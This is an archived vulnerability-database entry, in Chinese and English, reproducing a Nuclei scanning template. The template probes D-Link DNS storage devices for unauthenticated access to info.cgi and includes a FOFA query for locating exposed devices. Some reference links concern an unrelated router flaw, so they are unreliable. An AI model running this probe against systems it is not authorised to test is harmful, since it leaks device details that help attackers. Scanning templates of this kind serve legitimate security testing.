---
title: 'dlink-unauth-cgi-script: D-Link DNS Series CGI Script - Unauthenticated'
cve: ''
severity: 低危
type: ''
vendor: d-link
product: D-Link DNS Series
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-unauth-cgi-script.yaml
biupoc_url: https://poc.biu.life/ti/7nf1bavsJWgyld2CowjSEfESz4_jaYTOIojdXpTZD3iB769z8Pwr7e1QNM1b2YktLb6S2_aPryLkqog5fZ_xHIPhqxalBIvBFz9DO_IOq5qaPCAdon-CVA
references:
- https://www.vulncheck.com/advisories/dlink-dsl-command-injection-via-dns-configuration-endpoint
- https://fieldeffect.com/blog/legacy-d-link-routers-exploited-via-unauthenticated-dns-hijacking
- https://www.sentinelone.com/vulnerability-database/cve-2026-0625/
- https://nvd.nist.gov/vuln/detail/CVE-2026-0625
- https://www.bleepingcomputer.com/news/security/new-d-link-flaw-in-legacy-dsl-routers-actively-exploited-in-attacks/
- https://thehackernews.com/2026/01/active-exploitation-hits-legacy-d-link.html
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10488
- https://www.scribd.com/document/750003702/nykaa
- https://mygit.osfipin.com/release/152181209
---

# dlink-unauth-cgi-script: D-Link DNS Series CGI Script - Unauthenticated

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7nf1bavsJWgyld2CowjSEfESz4_jaYTOIojdXpTZD3iB769z8Pwr7e1QNM1b2YktLb6S2_aPryLkqog5fZ_xHIPhqxalBIvBFz9DO_IOq5qaPCAdon-CVA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：D-Link DNS Series
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability has been identified in the D-Link DNS series network storage devices, allowing for the exposure of sensitive device information to unauthorized actors. This vulnerability is due to an unauthenticated access flaw in the info.cgi script, which can be exploited via a simple HTTP GET request, affecting over 920,000 devices on the Internet.

## PoC

```yaml
id: dlink-unauth-cgi-script

info:
  name: D-Link DNS Series  CGI Script - Unauthenticated
  author: pussycat0x
  severity: low
  description: |
    A vulnerability has been identified in the D-Link DNS series network storage devices, allowing for the exposure of sensitive device information to unauthorized actors. This vulnerability is due to an unauthenticated access flaw in the info.cgi script, which can be exploited via a simple HTTP GET request, affecting over 920,000 devices on the Internet.
  reference:
    - https://github.com/netsecfish/info_cgi
  classification:
    cpe: cpe:2.3:h:dlink:dns-345:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: dlink
    product: dns-345
    fofa-query: "app=\"D_Link-DNS\""
  tags: unauth,dlink,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/info.cgi"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Product="
          - "Version="
          - "Model="
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201f77a79904b3fb46986096bf50e2b128d41e4566a7ee7b5c2c1173d1bb075bb5022100c1932521754d9a0857d488e72449dcbe6d34ff6fa2afc42bcff4c2a9a920f3b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-unauth-cgi-script-d-link-dns-series-cgi-script-unauthenticated.yaml`](../../pocs/2025/2025_dlink-unauth-cgi-script-d-link-dns-series-cgi-script-unauthenticated.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-unauth-cgi-script.yaml
- https://www.vulncheck.com/advisories/dlink-dsl-command-injection-via-dns-configuration-endpoint
- https://fieldeffect.com/blog/legacy-d-link-routers-exploited-via-unauthenticated-dns-hijacking
- https://www.sentinelone.com/vulnerability-database/cve-2026-0625/
- https://nvd.nist.gov/vuln/detail/CVE-2026-0625
- https://www.bleepingcomputer.com/news/security/new-d-link-flaw-in-legacy-dsl-routers-actively-exploited-in-attacks/
- https://thehackernews.com/2026/01/active-exploitation-hits-legacy-d-link.html
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10488
- https://www.scribd.com/document/750003702/nykaa
- https://mygit.osfipin.com/release/152181209
